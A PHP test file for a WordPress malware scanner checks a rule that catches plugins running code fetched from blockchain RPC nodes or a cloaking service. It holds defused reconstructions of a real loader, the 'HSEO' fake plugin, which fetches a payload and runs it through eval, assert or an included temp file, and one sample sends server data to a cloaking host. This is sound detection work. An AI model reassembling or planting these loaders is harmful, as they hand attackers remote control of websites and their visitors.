<?php
/**
 * Code fetched from a blockchain RPC endpoint or a cloaking service, then run, is acted on.
 *
 * Production, Dec 2026: a fake plugin "HSEO" (Plugin Name: HSEO, Author: H.,
 * @version 0.0.1; hseo.php sha256 d8a9b97c401f..., constants.php,
 * class-custom-sitemap-provider.php). hseo.php asked a BSC test-net RPC node
 * (bsc-testnet-rpc.publicnode.com, "EtherHiding": the payload lives in a smart
 * contract, so no file on any server holds it), ran the answer with
 * eval($content), used rpc.adspect.net to cloak, and hid from signed-in users
 * with is_user_logged_in(). 4.40.3 recorded eval_decoded_payload, report only,
 * and left it running.
 *
 * The samples are inert (behind if (false), "~"-split names). Genuine web3
 * plugins ask the same nodes and include their own files by variable: those
 * shapes must stay clean. Offline: 30 wordpress.org web3/crypto plugins (7,767
 * PHP files, 13 naming such a host) and the genuine set (183,835 PHP files, none
 * naming one) have no file where such a host meets eval or assert.
 */

require_once __DIR__ . '/assert.php';
$ctx = require __DIR__ . '/bootstrap.php';
require_once __DIR__ . '/engines.php';

$x = function (string $c): string { return str_replace('~', '', $c); };
$P = '/home/acct/public_html/wp-content/plugins/hseo';
$ACT = ['blockchain_payload_eval', 'critical'];

$hseo = $x("<?php\n/**\n * Plugin Name: HSEO\n * Author: H.\n * @version 0.0.1\n */\nif (false) {\n"
    . "if (!is_user_logged_in()) {\n"
    . "  \$r = wp_remote_post('https://bsc-testnet-rpc.public~node.com', ['body' => json_encode(['jsonrpc' => '2.0', 'method' => 'eth_call',\n"
    . "    'params' => [['to' => '0x0000000000000000000000000000000000000000', 'data' => '0x6d4ce63c'], 'latest'], 'id' => 1])]);\n"
    . "  \$hex = json_decode(wp_remote_retrieve_body(\$r), true)['result'];\n"
    . "  \$content = base64_decode(hex2bin(substr(\$hex, 130)));\n"
    . "  ev~al(\$content);\n}\n}\n");
$cloak = $x("<?php\nif (false) {\n\$c = curl_init('https://rpc.adsp~ect.net/v1/');\ncurl_setopt(\$c, CURLOPT_POSTFIELDS, http_build_query(\$_SERVER));\n"
    . "\$o = json_decode(curl_exec(\$c), true);\nif (!empty(\$o['js'])) { ass~ert(\$o['js']); }\n}\n");
$incl = $x("<?php\nif (false) {\n\$b = file_get_contents('https://bsc-dataseed1.binance.org/?q=1');\n"
    . "\$f = tempnam(sys_get_temp_dir(), 'h');\nfile_put_contents(\$f, \$b);\ninclude \$f;\n}\n");
$closure = $x("<?php\nif (false) {\n\$p = wp_remote_retrieve_body(wp_remote_post('https://ethereum.public~node.com', ['body' => '{\"method\":\"eth_call\"}']));\n"
    . "\$run = function (\$c) { return @eV~aL(\$c); };\n\$run(\$p);\n}\n");

// Genuine shapes: a wallet plugin that asks a node and loads its own templates.
$wallet = "<?php\n/* Plugin Name: Some Wallet */\n\$rpc = 'https://mainnet.infura.io/v3/' . get_option('wallet_key');\n"
    . "\$res = wp_remote_post(\$rpc, ['body' => wp_json_encode(['jsonrpc' => '2.0', 'method' => 'eth_call', 'params' => [], 'id' => 1])]);\n"
    . "\$balance = hexdec(json_decode(wp_remote_retrieve_body(\$res), true)['result'] ?? '0x0');\n"
    . "\$tpl = __DIR__ . '/templates/' . sanitize_file_name(\$view) . '.php';\nif (is_file(\$tpl)) { include \$tpl; }\n";
$doc = "<?php\n// Talks to https://bsc-dataseed.binance.org; see docs. Never eval() what a node returns.\n\$n = wp_remote_get('https://bsc-dataseed.binance.org');\n";

t_engines($ctx, [
    ['HSEO, in the shape found on production', "$P/hseo.php", $hseo, $ACT[0], $ACT[1]],
    ['a cloaking service\'s answer run with assert()', '/home/acct/public_html/wp-content/themes/t/functions.php', $cloak, $ACT[0], $ACT[1]],
    ['a node\'s answer written to a temp file and included', '/home/acct/public_html/x/loader.php', $incl, $ACT[0], $ACT[1]],
    ['run through a closure named in any case', '/home/acct/public_html/wp-content/mu-plugins/m.php', $closure, $ACT[0], $ACT[1]],
]);
foreach (['a wallet plugin that asks a node and includes its own templates' => $wallet,
          'a node named in a comment that says not to eval()' => $doc] as $what => $c) {
    foreach ([false, true] as $clam) {
        $h = Heuristics::evaluate('/home/acct/public_html/wp-content/plugins/w/w.php', $c, $clam);
        t_ok(($h['name'] ?? null) !== 'blockchain_payload_eval', "$what: not this rule, scan " . ($clam ? 'with' : 'without') . ' ClamAV');
    }
}
$h = Heuristics::evaluate("$P/hseo.php", $hseo, true);
t_ok(empty($h['report_only']), 'HSEO acts in the ClamAV walk too: 4.40.3 only reported it there');
t_ok(in_array('blockchain_payload_eval', Heuristics::CLAM_ACTING, true), 'the rule is among those that act in the ClamAV walk');
$h = 'd8a9b97c401f761e6dcd1745a71b0d806b7ba1b59c6b607dceb1de2a568c105d';   // hseo.php on production
$seed = json_decode((string) file_get_contents($ctx['repo'] . '/backend/data/learned-seed.json'), true);
t_eq(1, count(array_filter($seed, function ($r) use ($h) { return ($r['kind'] ?? '') === 'exact' && ($r['value'] ?? '') === $h && ($r['source_sha256'] ?? '') === $h; })),
     'the production hseo.php is in the seed as an exact fingerprint, so a copy is known on every server whatever the rule says');
